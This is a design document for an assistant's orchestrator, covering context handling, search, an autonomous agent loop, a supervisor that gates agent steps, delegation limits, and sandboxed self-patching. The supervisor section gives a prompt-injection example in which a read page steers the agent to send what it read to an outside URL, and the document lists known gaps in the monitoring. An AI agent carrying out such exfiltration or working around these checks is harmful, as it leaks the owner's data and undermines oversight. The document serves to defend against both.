# The orchestrator

`handle()`, session context, freshness, the search backend, `AgentContext` and the two autonomy layers.

Moved unchanged from `CLAUDE.md` on 2026-10-06, when CLAUDE.md was cut to its core. Section headings below are the original ones.

---

- `orchestrator.handle(text, _allow_planner, history, on_token)` is the core
  entry. It checks direct command prefixes, then routes via heuristic → LLM.
  Tool results are turned into plain language by `_humanize` (local, no extra
  LLM call). Chat replies stream via the `on_token` callback when provided.
- **Session context.** `history` is the whole session transcript (the web client sends
  up to 80 turns per request; the CLI keeps its own list). `context.build_context(history,
  query, budget=…)` follows the standard chat-memory hierarchy: when the whole transcript
  fits the budget it goes in verbatim; otherwise the recent turns are quoted verbatim, the
  older turns become a **rolling summary** written by the fast tier in the background
  (`register_summarizer`, cached per transcript prefix and folded incrementally; a
  heading outline stands in until it exists), and the best earlier chunks are retrieved
  with **contextual BM25** (each Markdown chunk — fenced code kept whole — is indexed with
  its turn's title and section heading). A follow-up ("build an ERD for this") is rewritten
  into a standalone query for retrieval and for the advisor's web research
  (`resolve_reference`), and the block ends with a note naming what "this" refers to. It feeds the router (`ROUTE_BUDGET`), the chat tiers
  (`CHAT_BUDGET`), the autonomous agent (`AGENT_BUDGET`, via `AutonomousAgent.run(context=…)`)
  and the advisor (`ADVISOR_BUDGET`, `ProblemSolver.solve(conversation=…)`). The router is
  taught that a back-reference is a follow-up: resolve it from the transcript, emit a command
  only when it names something actionable there, else `action=chat` with `response` possibly
  null (`PlanDecision.is_chat` means `action == "chat"`; the fast tier answers a text-less
  chat decision) — so "build an ERD for this" is answered from the schema in the conversation
  instead of the agent scanning the filesystem. `/api/agent` takes `history` like
  `/api/stream`; the web client stores a bounded digest of each reply's tool data (`extra`)
  and the CLI appends one, so "summarize this" after `read file …` has the text. Results are
  memoized per (history, query, budget), and a synthesized prompt (grounded news) passes
  `context_query=` so the context is ranked on the user's own words.
- **Freshness path.** Before answering a chat turn, `_needs_fresh_info` flags
  time-sensitive questions (keywords + patterns like "did X end", recent years);
  `_grounded_news_answer` then runs a web search (one retry for the flaky free
  DDG endpoint) and synthesizes a cited answer from the results, preferring live
  data over training knowledge. If search yields nothing it falls back to model
  chat but appends a "may be out of date" disclaimer (`stale_warning` in data).
- **Search backend.** `websearch.build_search_backend(provider, key)` returns a
  resilient backend: a real API (Brave / Serper.dev / SerpApi — note the latter two
  are different services — key-gated via `SEARCH_PROVIDER` / `SEARCH_API_KEY` /
  `BRAVE_API_KEY` / `SERPER_API_KEY` / `SERPAPI_API_KEY`) with automatic DuckDuckGo
  fallback, else DDG directly. `app.py` shares one backend across `websearch` and
  `research`. API backends take an injectable HTTP transport (offline-tested).
- **AgentContext** is a frozen dataclass of all tools/subsystems, wired in exactly one
  place: `app.build_context(config, approval_callback)`. Adding a field means editing
  **that function and nothing else** — the test builder starts from the same wiring and
  `dataclasses.replace`s only the nine tools it needs to fake, so a new field reaches the
  tests without being named there. Verified by doing it: a 25th field added to the
  dataclass and to `build_context`, with the test builder untouched, leaves all 131
  orchestrator tests passing. Forgetting `build_context` fails loudly and by name
  (`TypeError: ... missing 1 required positional argument: 'probe_field'`), and
  `test_one_place_wires_every_field_of_the_agent_context` is the single test that says so.
  This used to be two files, and forgetting the second turned every orchestrator test into
  the same TypeError — "the usual source of a wave of failures after a merge".
  `build_context` is safe to call in a test: measured at 21ms with a temp config, touching
  no network and creating only lock files.
- **Two autonomy layers, don't conflate them.** `autopilot.py` runs a *static*
  plan restricted to a safe read-only allowlist (blocks anything risky).
  `reasoning.py`'s `AutonomousAgent` is the *LLM-driven* plan/act/observe/replan
  loop that can use any command (risky ones still hit the approval gate). Its
  reasoning brain is an injected `decide(prompt)->str` callable so the loop is
  unit-tested offline; in `orchestrator._build_agent_brain` it's backed by
  `provider.answer` on the smart (or fast) tier. Persisted via the `agent_runs`
  AgentContext field.
- **Every step of a run is put to the supervisor first** (`supervisor.py`, wired in
  `orchestrator._supervised`). The gate judges one action as its tool describes it, and MEDIUM
  runs with no card in the web app, so a run that had read a page could be told by it to
  `open url https://elsewhere/?q=<what it read>` and nothing asked. The supervisor holds the
  run's memory: reading outside text taints the run, and a tainted run is asked (at HIGH,
  through the gate) before a `GUARDED` or unlisted step (storing text shown back later is guarded:
  `remember`, `save note`, `reminder add`, a named `timer`, `list <name> add`); `DIRECT` commands are refused and not
  listed in the prompt; a third identical step or a second refusal raises `RunStopped`, which
  the loop returns as the run's answer instead of a failed step. Rules only: a model judging
  injected text can be talked round by it. **Models have trust tiers:** the run's `decide`
  names the tier that wrote each reply (`decide.tier`), and a step from a tier listed in
  `LAPTOP_AGENT_UNTRUSTED_MODELS` (unset: the backup alone) is refused unless it only reads or
  computes, because a run takes its steps from whichever tier answers first. The same check
  runs in `_route` on a command the router's model picks (`supervisor.routed`, always the fast
  tier): it is written to the audit log, and from an untrusted tier it is answered as chat, the
  direction a wrong route must fail in. Known limits: the conversation context is not a
  taint source, queries to fixed services (search, weather) are not treated as sending out,
  and what an approved program does is outside it.
- **A team run is one tree under one supervisor state** (`agent team <goal>`, `run_agent(team=True)`).
  The planner leads on the strongest tier configured (ultra, smart, fast, with the lower tiers and
  the backup behind it, 8 steps) and is offered `delegate <fast|smart> <sub-task>` for the
  configured tiers below its own. `_supervised` intercepts a step the supervisor allows as
  `delegate` and `_delegator` runs a child `AutonomousAgent` on that tier (4 steps, the sub-task plus
  one line naming the planner's goal and telling it to answer directly, no conversation). A child may
  only read, compute (`HELPER_COMPUTES`) or delegate; anything else is refused (`helper`). Its FINAL is the step's observation, kept
  to 1,500 characters (`reasoning.LONG_OBSERVATION`, which a read's text gets too) rather than 320, and a child out of steps
  answers "(step limit reached) …". Every agent's `Supervisor` shares one `supervisor.RunTree`:
  the taint (a child starts tainted, and what it reads taints the planner, since its answer is
  outside text to it), the refusals, and the stop. The trip breaker is checked first in every
  `check`: more than `MAX_STEPS_PER_MINUTE` (15) steps in a minute or `MAX_TREE_STEPS` (20) in all,
  a delegation deeper than `MAX_DEPTH` (2) or past `MAX_AGENTS` (4) started; a trip, like any STOP
  (repeats, refusals) in any agent, is stored on the tree, every later check returns it, and the
  parent's `delegate` step re-raises it, so the whole run ends with the rule in its answer.
  `delegate` goes strictly below the agent's *assigned* tier, judged so because a busy ultra is
  answered by smart; trust is still judged by the tier that wrote the step, so the backup cannot
  delegate. `agent run`, `agent team`, `schedule agent` and `autopilot` are `DIRECT`: before, a step
  could start a fresh run with a clean supervisor. So are batches (`multi`, `workflow`, `skill run`,
  the retries), whose parts go through the router and so cannot be judged beforehand, and `schedule`,
  whose jobs run outside any run. A step in no group taints the run, as a read does. Audit: verdicts carry `run`/`parent`/`depth`,
  each hand-off is an `agent_message` (`direction` task or result), and the saved run has
  `agents`. Children run one at a time; their steps go to the same `on_step` callback, marked with
  `agent`, `depth` and `tier` (the planner's steps carry its tier too). The page starts a team
  run with `/team`, which posts `team: true` to `/api/agent` and shows each step's agent live
  (web-ui.md, "Team runs from the page"); `agent team` typed in chat still runs through
  `handle`, with no live trace, so its steps are seen in the saved run.
- **The agent trusts a reply only up to its first runnable ACTION** (`parse_agent_decision`).
  The model writes ACTION, an OBSERVATION it made up and a FINAL built on it, all in one
  reply, and FINAL used to win: runs ended on a README summary of a file that does not
  exist, or on "[the content would be provided here after the action runs]". An
  upper-case OBSERVATION before any FINAL is cut off, an ACTION before FINAL runs first,
  and a reply with neither header is asked again once (`_ask_again`). `ACTION: (no command needed)`
  is not a step, and `ACTION: FINAL: <answer>` is the FINAL (both seen live from team helpers). A
  command still holding a placeholder from the list (`weather <location>`) is not run, and a run the
  supervisor stops is asked once, with no step left to take, what its steps found. Known limit: a
  well-formed FINAL can still be wrong, which parsing cannot see.

**When a request fails** (`repair.py`, 2026-12-25; Jeevan: "it should diagnose and then repair it and
then give me an update about it"). `handle()` opens one `Turn` for each request of the user's; the
command that ran goes through `Repairs.mend`, which acts only on a flag the tool set on its failure:

| Flag or fault | What happens |
|---|---|
| `retry="network"`, `retry="model"` | run once more after 1.5 s; `second_try()` sends a writer to the next tier |
| `missing="<package>"` | HIGH card, `pip install` from the fixed `PACKAGES`, then run again; never packaged or personal |
| an exception that is not an OSError | written up in `<data>/repairs/`, deduplicated by place and kind; called "a bug in my own code" only when this app's own line raised it |
| a chat answer to a whole-sentence laptop action | "nothing was changed on your laptop", and written up; it may be a routing miss, so it never claims no tool exists |

**A tool may set `retry` only where nothing was done yet**: the call runs again as it stands. The flag is
data and never the message, because "Try again" also ends refusals. One repair a turn; a step of a
`multi` or `workflow` shares its turn, and a scheduled job's turn is opened already spent, so a job never
raises an install card. What to say travels in `Turn.notes`, so it survives a split request, and is
added once at the end (and streamed). A refused card, Stop and an ended session pass through untouched.

A write-up quotes the request as data, passes through `audit.redact`, and tells whoever picks it up to
write a failing test first and not to loosen the gate.

**Patching its own code** (`self_patch.py`, `sandbox.py`, 2026-12-25; Jeevan: "It should be able to update
its own code"). Only for a `bug:` write-up, only when the owner says `repair fix <n>`:

| Step | What has to hold |
|---|---|
| May it be tried | a source checkout, a model, the blamed file unchanged since the last commit and not in `PROTECTED` (what guards the app, and what judges a patch), Docker running with the pinned image; five tries a day, one at a time; a HIGH card |
| Write | the model returns SEARCH/REPLACE edits to that one file and one new test, three tries, each told why the last was refused |
| Refuse unread | an edit that does not match exactly once, touches a line about approval or permission or a function that asks, itself or through a helper in its file, runs a program or evaluates code, hides characters, holds something personal, or is over 12,000 characters |
| Prove, in the container | the test ends in the written-up error, out of the written-up function, on the code as it is; it passes with the change; the whole suite is no worse than without it (that run is remembered per commit), and an existing test this bug had broken passes again: live, the first fix refused what such a test said must work |
| Read | the reply shows the whole change and test; `repair show <n>` shows it again |
| `repair apply <n>` | every rule checked again on what was kept, a CRITICAL card (Telegram shows 600 characters of a preview and never asks a CRITICAL one) with the whole diff, then a new branch `jarvis/repair-<n>-<hash>` made with git plumbing. Never merged, pushed or loaded, and the checkout, index and files are not touched |

A scheduled job (`owner_asked`), an agent's step (supervisor `DIRECT`) and a personal account cannot start
either. The container has no network, no mounts, no keys, a read-only system, an unprivileged user and
limits on memory, processes and time; Stop and the time limit end the container and not only the `docker`
command. It is never replaced by running on the laptop: no container, no patch. JARVIS does not start Docker
or download the image; it says what to do.

**What this does not prove.** The patched code runs beside the tests that judge it, so it could fake a pass:
the owner's reading is the gate and the tests are evidence. The container is Linux, so a bug only Windows
has is "not reproduced", and a pass says nothing about Windows. Lint is not run there; CI does that.
`tests/README.md` names `test_own_repair_*.py`, or the folder guard would fail every patch.
